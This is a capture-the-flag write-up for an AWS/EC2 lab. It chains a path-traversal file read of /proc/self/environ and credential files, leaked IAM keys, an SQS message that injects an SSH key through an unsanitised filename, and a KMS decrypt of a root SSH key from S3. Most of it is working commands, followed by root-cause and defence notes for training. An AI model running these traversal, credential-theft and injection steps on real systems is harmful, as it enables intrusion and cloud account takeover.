# Queued (Medium) - AWS / EC2

**HackSmarter lab:** https://www.hacksmarter.org/courses/6afb942e-3060-4f4f-84bf-48d572a46181/take

> **Chain:** LFI reads `/proc/self/environ` -> leaked IAM keys -> read a cron script that consumes an SQS queue and trusts the message for a filename -> queue-inject an `authorized_keys` write as `gregor` -> gregor's second IAM creds -> S3 `access.enc` + over-permissive `kms:Decrypt` -> root SSH key.
> No VPN; you get the EC2 public IP. **AWS keys are always redacted; flags are per-deployment.**

## Foothold: LFI -> process environment -> cloud keys

Port 8080 runs a Flask "Nyan CMS" with an `/editor?file=` endpoint that is a straight path traversal:

```
$ curl 'http://$T:8080/editor?file=../../../../etc/passwd'   # -> root, ubuntu, gregor
```

The highest-value file to read after `/etc/passwd` is **`/proc/self/environ`** - a web app's secrets are usually injected as env vars:

```
$ curl 'http://$T:8080/editor?file=../../../../proc/self/environ' -o env.bin
# parse the NUL-separated dump and lift the secrets:
AWS_ACCESS_KEY_ID = AKIA<redacted>
AWS_SECRET_ACCESS_KEY = <redacted>
```

```
$ export AWS_ACCESS_KEY_ID=... AWS_SECRET_ACCESS_KEY=...
$ aws sts get-caller-identity          # user/web, account <acct>
$ aws sqs list-queues                  # https://sqs.us-east-1.amazonaws.com/<acct>/reports
```

## Privesc to gregor: SQS consumer injection

More LFI shows a cron job and the script it runs:

```
$ curl 'http://$T:8080/editor?file=../../../../etc/crontab'     # */1 * * * * gregor /bin/bash /opt/report.sh
$ curl 'http://$T:8080/editor?file=../../../../opt/report.sh'
```

`report.sh` pulls a message off the `reports` queue and does, as **gregor**:

```bash
filename=$(echo "$report" | cut -d ',' -f 1 | cut -d '=' -f 2)
content=$(echo "$report" | cut -d ',' -f 2- | cut -d '=' -f 2-)
echo "$content" > "/home/gregor/reports/$filename"
```

`$filename` is attacker-controlled and unsanitised -> path-traverse it to write gregor's `authorized_keys`:

```
$ ssh-keygen -t ed25519 -f gkey -N '' -C ''
$ aws sqs send-message --queue-url https://sqs.us-east-1.amazonaws.com/<acct>/reports \
    --message-body "filename=../.ssh/authorized_keys,content=$(cat gkey.pub)"
# cron fires within a minute:
$ ssh -i gkey gregor@$T            # user flag; also read ~/.aws/credentials (a 2nd IAM identity)
```

## Root: S3 + KMS

gregor's second IAM identity can list S3 and decrypt with KMS:

```
$ aws s3 ls                                   # backups-<id>
$ aws s3 cp s3://backups-<id>/access.enc .    # JSON: {"CiphertextBlob":"AQIC..."}
# access.enc is the output of a prior `aws kms encrypt` - pull the blob out, b64-decode, decrypt:
$ python3 -c 'import json,base64;open("ct","wb").write(base64.b64decode(json.load(open("access.enc"))["CiphertextBlob"]))'
$ aws kms decrypt --ciphertext-blob fileb://ct --query Plaintext --output text | base64 -d > root_key
$ head -1 root_key        # -----BEGIN OPENSSH PRIVATE KEY-----
$ chmod 600 root_key && ssh -i root_key root@$T     # uid=0 -> root flag
```

## Why it works / root cause

- **Secrets in the process environment + a file-read bug.** `/proc/self/environ` turns any LFI into cloud-credential theft. Don't inject long-lived AWS keys as env vars into an internet-facing app; use an instance role with least privilege.
- **A consumer that trusts queue input.** `report.sh` used the message body as a filename with no validation - a classic injection into a privileged worker. Treat queue messages as untrusted; validate/whitelist the filename; never write to a path built from the body.
- **Over-permissive `kms:Decrypt`.** gregor's role could decrypt a backup blob containing the root key. Scope KMS key policies to the specific principals/grants that need them; don't store a root SSH key in S3 at all.

## Defence

- Fix the traversal (resolve against an allow-list, never build a path from input), and don't expose a dev server on 8080.
- Instance roles over static keys; least-privilege IAM (`sqs:SendMessage` to a locked-down principal, no broad `kms:Decrypt`).
- Validate queue message fields server-side; a worker running as another user must not act on unvalidated input.
